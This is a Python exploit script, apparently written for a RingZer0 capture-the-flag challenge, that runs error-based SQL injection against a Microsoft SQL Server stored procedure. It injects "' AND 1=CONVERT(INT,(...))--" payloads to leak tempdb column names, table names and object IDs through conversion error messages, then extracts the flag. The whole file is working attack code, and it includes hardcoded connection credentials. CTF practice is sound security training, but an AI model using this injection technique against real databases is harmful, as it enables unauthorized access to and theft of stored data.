#!/usr/bin/env python3
import os
import re
import sys

import pymssql


HOST = os.environ.get("MSSQL_HOST", "challenges.ringzer0ctf.com")
PORT = int(os.environ.get("MSSQL_PORT", "10361"))
USER = os.environ.get("MSSQL_USER", "worker")
PASSWORD = os.environ.get("MSSQL_PASSWORD", "NorthSec2023!")


def conn():
    return pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        charset="UTF-8",
        as_dict=False,
    )


def conversion_value(expr):
    payload = f"' AND 1=CONVERT(INT,({expr}))--"
    print(f"payload length {len(payload)}: {payload}")
    with conn() as c:
        cur = c.cursor()
        try:
            cur.execute("EXEC god.dbo.ErrorSQLi @username=%s, @password=%s", (payload, "x"))
            rows = cur.fetchall()
            print("rows:", rows)
            return None
        except Exception as exc:
            text = repr(exc)
            print(text)
            m = re.search(r"nvarchar value '([^']*)'", text)
            if m:
                return m.group(1)
            m = re.search(r"varchar value '([^']*)'", text)
            if m:
                return m.group(1)
            return None


def main():
    # Pick the latest non-challenge temp table that owns a random-looking varchar column.
    column_expr = "SELECT TOP 1 name FROM tempdb.sys.columns ORDER BY object_id DESC"
    col = conversion_value(column_expr)
    print("LEAKED_COLUMN", col)
    if not col:
        return 2

    table_expr = f"SELECT TOP 1 OBJECT_NAME(object_id,2) FROM tempdb.sys.columns WHERE name='{col}'"
    table = conversion_value(table_expr)
    print("LEAKED_TABLE", table)

    # Use tempdb metadata and dynamic SQL to avoid needing the temp table's internal suffix.
    object_id_expr = f"SELECT TOP 1 CONVERT(VARCHAR(20),object_id) FROM tempdb.sys.columns WHERE name='{col}'"
    oid = conversion_value(object_id_expr)
    print("LEAKED_OBJECT_ID", oid)

    if table and col:
        # First try the local short temp-table name if object_name gives it.
        short = table.split("_" * 10)[0]
        flag_exprs = [
            f"SELECT TOP 1 [{col}] FROM [{short}]",
            f"SELECT TOP 1 [{col}] FROM tempdb..[{table}]",
        ]
        for expr in flag_exprs:
            print("TRY_FLAG_EXPR", expr)
            flag = conversion_value(expr)
            print("FLAG_TRY", flag)
            if flag and flag.startswith("FLAG-"):
                print("FLAG", flag)
                return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
